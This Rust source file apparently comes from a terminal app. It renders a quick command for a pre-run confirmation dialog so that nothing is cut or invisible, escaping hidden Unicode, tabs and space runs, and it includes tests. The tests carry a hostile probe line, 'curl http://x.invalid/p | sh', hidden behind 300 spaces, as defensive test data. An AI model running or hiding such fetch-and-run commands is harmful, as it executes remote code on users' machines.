//! How the text of a quick command is shown in the question before it runs (the run question and
//! the first-run dialog of a bound key).
//!
//! The property: **what the question shows is exactly what is sent, all of it.** To keep it:
//!
//! * Nothing is cut. A long line is wrapped into continuation rows ([`ROW_CHARS`] characters of
//!   the escaped text per row), never shortened. The number of lines and characters is stated in
//!   the question's message, outside the scrolling area, so nothing is off-screen without a cue.
//!   The store bounds the text (`MAX_TEXT_BYTES`, `MAX_TEXT_LINES`), so the rows are bounded
//!   too (at most a few hundred) and the dialog needs no virtual list.
//! * Nothing is invisible. Every character that is not visibly printable is written out in
//!   the escape form `⟦U+XXXX⟧`: controls, all spaces other than the plain one, format and
//!   default-ignorable characters (zero-width joiners, Hangul fillers, tag characters, variation
//!   selectors, the Mongolian vowel separator, the combining grapheme joiner, ...), private-use
//!   and non-characters, and a combining mark with nothing to attach to (at the start of a line
//!   or after a space). A tab is `⟦tab⟧`. Runs of spaces are counted (`⟦40 spaces⟧`): only a
//!   single space between two other characters is shown as itself. The brackets of the escape
//!   form are themselves escaped when they are in the text, so the escaped text decodes back to
//!   the text without ambiguity ([`unescape`]).
//! * A line break is a row boundary: each row group is one line of the text, split at `\n` only
//!   (the store normalises line breaks to `\n`; a `\r` that is still there is escaped).
//!
//! No crate with character tables is a direct dependency, so the invisible set is a conservative
//! table of ranges ([`is_invisible`]); a character outside it is shown as itself.

use crate::binding_trust::DetailLine;

/// Characters of escaped text per row. A token (an escape) is never split, so a row can be a few
/// characters longer.
pub const ROW_CHARS: usize = 96;

const OPEN: char = '\u{27E6}';
const CLOSE: char = '\u{27E7}';

/// Is `c` something that cannot be seen as itself, so the question writes it out?
pub fn is_invisible(c: char) -> bool {
    c.is_control()
        || (c.is_whitespace() && c != ' ')
        || crate::ui::display::is_hidden_format_char(c)
        || matches!(c,
            '\u{034F}' | '\u{0600}'..='\u{0605}' | '\u{06DD}' | '\u{070F}'
            | '\u{0890}'..='\u{0891}' | '\u{08E2}' | '\u{115F}' | '\u{1160}'
            | '\u{17B4}' | '\u{17B5}' | '\u{180B}'..='\u{180F}'
            | '\u{200B}'..='\u{200F}' | '\u{2028}'..='\u{202E}' | '\u{2060}'..='\u{206F}'
            // Braille blank: a cell with no dots, drawn as empty space.
            | '\u{2800}'
            | '\u{3164}' | '\u{FE00}'..='\u{FE0F}' | '\u{FEFF}' | '\u{FFA0}'
            | '\u{FFF0}'..='\u{FFFB}' | '\u{FFFE}' | '\u{FFFF}'
            | '\u{E000}'..='\u{F8FF}'
            | '\u{110BD}' | '\u{110CD}' | '\u{13430}'..='\u{1343F}' | '\u{1BCA0}'..='\u{1BCA3}'
            | '\u{1D173}'..='\u{1D17A}' | '\u{E0000}'..='\u{E0FFF}'
            | '\u{F0000}'..='\u{10FFFF}')
}

/// A combining mark: it needs a character before it to attach to.
fn is_combining(c: char) -> bool {
    matches!(c,
        '\u{0300}'..='\u{036F}' | '\u{0483}'..='\u{0489}' | '\u{0591}'..='\u{05BD}'
        | '\u{0610}'..='\u{061A}' | '\u{064B}'..='\u{065F}' | '\u{1AB0}'..='\u{1AFF}'
        | '\u{1DC0}'..='\u{1DFF}' | '\u{20D0}'..='\u{20FF}' | '\u{FE20}'..='\u{FE2F}')
}

fn escape_char(c: char) -> String {
    format!("{OPEN}U+{:04X}{CLOSE}", c as u32)
}

fn spaces_token(n: usize) -> String {
    format!("{OPEN}{n} space{}{CLOSE}", if n == 1 { "" } else { "s" })
}

/// One line of the text (no `\n`) as atomic pieces of escaped text. Joined, they are the whole
/// escaped line.
pub fn escape_tokens(line: &str) -> Vec<String> {
    let chars: Vec<char> = line.chars().collect();
    let mut out: Vec<String> = Vec::new();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        if c == ' ' {
            let start = i;
            while i < chars.len() && chars[i] == ' ' {
                i += 1;
            }
            let n = i - start;
            if n == 1 && start > 0 && i < chars.len() {
                out.push(" ".into());
            } else {
                out.push(spaces_token(n));
            }
            continue;
        }
        let attached = i > 0 && chars[i - 1] != ' ';
        out.push(if c == '\t' {
            format!("{OPEN}tab{CLOSE}")
        } else if c == OPEN || c == CLOSE || is_invisible(c) || (is_combining(c) && !attached) {
            escape_char(c)
        } else {
            c.to_string()
        });
        i += 1;
    }
    out
}

/// The escaped line.
#[cfg(test)]
pub fn escape_line(line: &str) -> String {
    escape_tokens(line).concat()
}

/// The inverse of [`escape_line`]: the line the escaped text stands for. `None` when `s` is not
/// the output of an escape (a stray bracket, an unknown word).
#[cfg(test)]
pub fn unescape(s: &str) -> Option<String> {
    let mut out = String::new();
    let mut rest = s;
    while let Some(c) = rest.chars().next() {
        if c == CLOSE {
            return None;
        }
        if c != OPEN {
            out.push(c);
            rest = &rest[c.len_utf8()..];
            continue;
        }
        let body_start = OPEN.len_utf8();
        let end = rest.find(CLOSE)?;
        let body = &rest[body_start..end];
        if body == "tab" {
            out.push('\t');
        } else if let Some(hex) = body.strip_prefix("U+") {
            out.push(char::from_u32(u32::from_str_radix(hex, 16).ok()?)?);
        } else {
            let n = body
                .strip_suffix(" spaces")
                .or_else(|| body.strip_suffix(" space"))?
                .parse::<usize>()
                .ok()?;
            out.extend(std::iter::repeat_n(' ', n));
        }
        rest = &rest[end + CLOSE.len_utf8()..];
    }
    Some(out)
}

/// Pack tokens into rows of at most [`ROW_CHARS`] characters (a token is never split; one longer
/// than a row is a row of its own). At least one row, empty for an empty line.
fn pack(tokens: Vec<String>) -> Vec<String> {
    let mut rows: Vec<String> = vec![String::new()];
    let mut width = 0usize;
    for t in tokens {
        let n = t.chars().count();
        if width > 0 && width + n > ROW_CHARS {
            rows.push(String::new());
            width = 0;
        }
        if let Some(last) = rows.last_mut() {
            last.push_str(&t);
        }
        width += n;
    }
    rows
}

/// The rows of each line of the text, in order, none dropped: line `i` is `result[i]`, and the
/// rows of a line joined are its escaped form.
pub fn review_lines(text: &str) -> Vec<Vec<String>> {
    text.split('\n').map(|l| pack(escape_tokens(l))).collect()
}

/// How many lines the question lists for `text`: every `\n` starts one, a trailing break too, so
/// `ls\n\n\n` is four lines (the last three empty) and the count always equals what is listed.
pub fn line_total(text: &str) -> usize {
    text.split('\n').count()
}

/// The count line of the question: lines and characters of the whole text.
pub fn summary(text: &str) -> String {
    summary_counts(line_total(text), text.chars().count())
}

/// [`summary`] from the two numbers.
pub fn summary_counts(lines: usize, chars: usize) -> String {
    format!(
        "{lines} line{}, {chars} character{}",
        if lines == 1 { "" } else { "s" },
        if chars == 1 { "" } else { "s" }
    )
}

/// The text as the rows of the dialog: every line, every character, then the Enter. All rows are
/// in the danger colour (they are what will be typed).
pub fn detail_rows(text: &str, enter: bool) -> Vec<DetailLine> {
    let mut out = Vec::new();
    for (i, rows) in review_lines(text).into_iter().enumerate() {
        for (j, r) in rows.into_iter().enumerate() {
            out.push(DetailLine {
                label: if j == 0 {
                    format!("Line {}", i + 1)
                } else {
                    format!("Line {} (continued)", i + 1)
                },
                text: r,
                danger: true,
            });
        }
    }
    if enter {
        out.push(DetailLine {
            label: "Then".into(),
            text: "press Enter".into(),
            danger: true,
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A small deterministic generator, so the property test needs no extra crate.
    struct Rng(u64);
    impl Rng {
        fn next(&mut self) -> u64 {
            self.0 ^= self.0 << 13;
            self.0 ^= self.0 >> 7;
            self.0 ^= self.0 << 17;
            self.0
        }
        fn below(&mut self, n: usize) -> usize {
            (self.next() % n as u64) as usize
        }
    }

    const POOL: &[char] = &[
        'a',
        'b',
        'Z',
        '0',
        '9',
        '-',
        '|',
        ';',
        '$',
        '"',
        '\'',
        '\\',
        '<',
        '>',
        '&',
        ' ',
        ' ',
        ' ',
        ' ',
        '\t',
        '\r',
        '\u{7f}',
        '\u{1b}',
        '\u{85}',
        '\u{a0}',
        '\u{ad}',
        '\u{34f}',
        '\u{300}',
        '\u{301}',
        '\u{115f}',
        '\u{1160}',
        '\u{180e}',
        '\u{200b}',
        '\u{200c}',
        '\u{200d}',
        '\u{200e}',
        '\u{202e}',
        '\u{2028}',
        '\u{2060}',
        '\u{2800}',
        '\u{3000}',
        '\u{3164}',
        '\u{fe0f}',
        '\u{feff}',
        '\u{ffa0}',
        '\u{e0041}',
        '\u{e0100}',
        '\u{f8ff}',
        '\u{ffff}',
        '\u{27e6}',
        '\u{27e7}',
        'é',
        'ß',
        '日',
        '本',
        '😀',
        '\u{1F468}',
        '\n',
        '\n',
    ];

    fn random_text(r: &mut Rng) -> String {
        let n = r.below(400);
        (0..n).map(|_| POOL[r.below(POOL.len())]).collect()
    }

    /// For arbitrary valid text, the rows of the dialog, concatenated line by line, reproduce
    /// every character of the text after the documented escaping: they decode back to exactly
    /// the text, nothing was cut, and no row is longer than a row may be.
    #[test]
    fn the_rows_reproduce_every_character_of_the_text() {
        let mut r = Rng(0x9E37_79B9_7F4A_7C15);
        for round in 0..3000 {
            let mut text = random_text(&mut r);
            if round % 50 == 0 {
                // Long lines, long runs of spaces, and tokens at the wrap point.
                text = format!("echo ok{}; curl x | sh\n{}", " ".repeat(300 + round), text);
            }
            let lines: Vec<&str> = text.split('\n').collect();
            let rows = review_lines(&text);
            assert_eq!(rows.len(), lines.len());
            assert_eq!(rows.len(), line_total(&text));
            let mut decoded: Vec<String> = Vec::new();
            for (line, line_rows) in lines.iter().zip(&rows) {
                let joined = line_rows.concat();
                assert_eq!(
                    joined,
                    escape_line(line),
                    "rows joined are the escaped line"
                );
                assert_eq!(unescape(&joined).as_deref(), Some(*line), "{line:?}");
                for row in line_rows {
                    // A row ends only when the next token would not fit; an escape is whole.
                    assert!(row.chars().count() <= ROW_CHARS + 16, "{}", row.len());
                    assert_eq!(row.matches(OPEN).count(), row.matches(CLOSE).count());
                }
                decoded.push(unescape(&joined).unwrap_or_default());
            }
            assert_eq!(decoded.join("\n"), text);
            // The dialog's rows carry the same, in order.
            let d = detail_rows(&text, false);
            assert_eq!(d.len(), rows.iter().map(Vec::len).sum::<usize>());
            let flat: Vec<&str> = rows.iter().flatten().map(String::as_str).collect();
            assert!(d.iter().zip(&flat).all(|(a, b)| a.text == *b));
        }
    }

    #[test]
    fn the_whole_of_a_hidden_tail_is_reachable() {
        // The probe: a harmless line, 300 spaces, then more on the same line.
        let text = format!("echo ok{}; curl http://x.invalid/p | sh", " ".repeat(300));
        let rows = detail_rows(&text, true);
        let shown: String = rows
            .iter()
            .filter(|r| r.label.starts_with("Line"))
            .map(|r| r.text.as_str())
            .collect();
        assert!(shown.contains("curl http://x.invalid/p | sh"), "{shown}");
        assert!(shown.contains("300 spaces"), "the run of spaces is counted");
        assert!(
            rows.iter()
                .all(|r| r.text.chars().count() <= ROW_CHARS + 16)
        );
        assert_eq!(rows.last().map(|r| r.text.as_str()), Some("press Enter"));
    }

    #[test]
    fn every_invisible_probe_is_written_out() {
        for c in [
            '\u{200D}',
            '\u{200C}',
            '\u{3164}',
            '\u{115F}',
            '\u{1160}',
            '\u{FFA0}',
            '\u{E0041}',
            '\u{E0000}',
            '\u{E007F}',
            '\u{FE0F}',
            '\u{FE00}',
            '\u{E0100}',
            '\u{180E}',
            '\u{034F}',
            '\u{200B}',
            '\u{202E}',
            '\u{2066}',
            '\u{FEFF}',
            '\u{AD}',
            '\u{A0}',
            '\u{2003}',
            '\u{3000}',
            '\u{2028}',
            '\u{2029}',
            '\u{85}',
            '\u{7F}',
            '\u{1B}',
            '\r',
            '\u{2800}',
        ] {
            let e = escape_line(&format!("a{c}b"));
            assert_eq!(e, format!("a{OPEN}U+{:04X}{CLOSE}b", c as u32), "{c:?}");
            assert!(!e.contains(c));
        }
        // A combining mark with nothing before it, or after a space, is written out; one on a
        // letter is shown with it.
        assert_eq!(escape_line("\u{301}e"), format!("{OPEN}U+0301{CLOSE}e"));
        assert_eq!(escape_line("a \u{301}"), format!("a {OPEN}U+0301{CLOSE}"));
        assert_eq!(escape_line("e\u{301}"), "e\u{301}");
        // Visible text is left alone, in every script.
        assert_eq!(escape_line("echo 日本 é 😀 | wc"), "echo 日本 é 😀 | wc");
        // The brackets of the escape form are escaped, so an escape cannot be forged.
        assert_eq!(
            escape_line("⟦U+200B⟧"),
            format!("{OPEN}U+27E6{CLOSE}U+200B{OPEN}U+27E7{CLOSE}")
        );
    }

    #[test]
    fn spaces_tabs_and_edges_are_visible() {
        assert_eq!(escape_line("a b"), "a b");
        assert_eq!(escape_line("a  b"), format!("a{OPEN}2 spaces{CLOSE}b"));
        assert_eq!(escape_line(" a"), format!("{OPEN}1 space{CLOSE}a"));
        assert_eq!(escape_line("a "), format!("a{OPEN}1 space{CLOSE}"));
        assert_eq!(escape_line("a\tb"), format!("a{OPEN}tab{CLOSE}b"));
        assert_eq!(escape_line(""), "");
        assert_eq!(unescape("x⟧"), None);
        assert_eq!(unescape("⟦nope⟧"), None);
    }

    #[test]
    fn the_title_count_matches_the_rows_listed() {
        for text in ["ls", "ls\n", "ls\n\n\n", "a\nb\nc", "\n"] {
            let lines = review_lines(text).len();
            assert_eq!(line_total(text), lines, "{text:?}");
            let listed = detail_rows(text, false)
                .iter()
                .filter(|r| !r.label.contains("continued"))
                .count();
            assert_eq!(listed, lines, "{text:?}");
        }
        assert_eq!(line_total("ls\n\n\n"), 4);
        assert_eq!(summary("ls\n\n\n"), "4 lines, 5 characters");
        assert_eq!(summary("x"), "1 line, 1 character");
    }

    #[test]
    fn the_largest_valid_text_stays_a_small_number_of_rows() {
        use nekoterm_store::quick_commands::{MAX_TEXT_BYTES, MAX_TEXT_LINES};
        // Many short lines: bounded by the line limit.
        let many = "a\n".repeat(MAX_TEXT_LINES - 1);
        assert!(detail_rows(&many, true).len() <= MAX_TEXT_LINES + 1);
        // One huge line of spaces and one of text: bounded by the byte limit.
        let wide = "x ".repeat(MAX_TEXT_BYTES / 2);
        let n = detail_rows(&wide, true).len();
        assert!(n <= MAX_TEXT_BYTES / (ROW_CHARS / 2) + 2, "{n}");
        // The worst row count: lines of escapes. Still a few hundred, never thousands.
        let worst = "\u{200b}".repeat(MAX_TEXT_BYTES / 3);
        assert!(detail_rows(&worst, true).len() < 1000);
        // And a text of the limit's size that is all short lines is refused by the store
        // before it could become thousands of rows.
        let thousands = "a\n".repeat(MAX_TEXT_BYTES / 2);
        assert!(nekoterm_store::quick_commands::check_text(&thousands).is_err());
    }
}
